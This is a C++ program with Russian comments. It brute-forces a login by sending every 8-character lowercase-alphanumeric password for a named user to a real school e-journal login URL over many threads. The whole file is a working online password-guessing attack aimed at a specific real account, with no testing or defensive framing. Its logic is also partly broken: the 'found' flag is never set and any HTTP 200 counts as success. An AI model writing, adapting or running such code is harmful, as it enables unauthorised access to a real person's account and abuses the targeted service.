#include <atomic>
#include <chrono>
#include <curl/curl.h>
#include <iostream>
#include <string>
#include <thread>
#include <vector>

const char charset[] = "0123456789abcdefghijklmnopqrstuvwxyz";
const int charset_size = 36;
std::atomic<bool> found(false);
std::atomic<long long> total_attempts(0);

size_t WriteCallback(void *contents, size_t size, size_t nmemb,
                     std::string *response) {
  size_t totalSize = size * nmemb;
  response->append((char *)contents, totalSize);
  return totalSize;
}

bool checkPassword(const std::string &password) {
  CURL *curl;
  CURLcode res;
  std::string response;
  long long http_code = 0;

  curl = curl_easy_init();
  if (!curl)
    return false;

  std::string postData = "username=tainitsky&password=" + password;

  curl_easy_setopt(curl, CURLOPT_URL, "https://agym.eljur.ru/ajaxauthorize");
  curl_easy_setopt(curl, CURLOPT_POSTFIELDS, postData.c_str());
  curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, WriteCallback);
  curl_easy_setopt(curl, CURLOPT_WRITEDATA, &response);

  struct curl_slist *headers = NULL;
  headers = curl_slist_append(
      headers, "Content-Type: application/x-www-form-urlencoded");
  curl_easy_setopt(curl, CURLOPT_HTTPHEADER, headers);

  res = curl_easy_perform(curl);
  curl_easy_getinfo(curl, CURLINFO_RESPONSE_CODE, &http_code);

  if (res == CURLE_OK) {
    if (http_code == 200)
      return true;
  }

  curl_slist_free_all(headers);
  curl_easy_cleanup(curl);
  return false;
}

void bruteForceRange(int start_i0, int end_i0) {
  std::string password(8, ' '); // Используем std::string вместо char[]

  for (int i0 = start_i0; i0 < end_i0 && !found; i0++) {
    password[0] = charset[i0];
    for (int i1 = 0; i1 < charset_size && !found; i1++) {
      password[1] = charset[i1];
      for (int i2 = 0; i2 < charset_size && !found; i2++) {
        password[2] = charset[i2];
        for (int i3 = 0; i3 < charset_size && !found; i3++) {
          password[3] = charset[i3];
          for (int i4 = 0; i4 < charset_size && !found; i4++) {
            password[4] = charset[i4];
            for (int i5 = 0; i5 < charset_size && !found; i5++) {
              password[5] = charset[i5];
              for (int i6 = 0; i6 < charset_size && !found; i6++) {
                password[6] = charset[i6];
                for (int i7 = 0; i7 < charset_size && !found; i7++) {
                  password[7] = charset[i7];
                  std::cout << password << " ";

                  if (checkPassword(password)) {
                    std::cout << "Пароль найден: " << password << std::endl;
                    return;
                  }
                }
              }
            }
          }
        }
      }
    }
  }
}

void multiThreadedBruteForce() {
  auto start = std::chrono::high_resolution_clock::now();
  const int num_threads = std::thread::hardware_concurrency();
  std::vector<std::thread> threads;

  int chunk = charset_size / num_threads;

  for (int i = 0; i < num_threads; i++) {
    int start_range = i * chunk;
    int end_range = (i == num_threads - 1) ? charset_size : (i + 1) * chunk;
    threads.emplace_back(bruteForceRange, start_range, end_range);
  }

  for (auto &t : threads) {
    t.join();
  }

  auto end = std::chrono::high_resolution_clock::now();
  auto duration =
      std::chrono::duration_cast<std::chrono::milliseconds>(end - start);
}

int main() {
  multiThreadedBruteForce();

  if (!found) {
    std::cout << "Пароль не найден" << std::endl;
  }

  return 0;
}
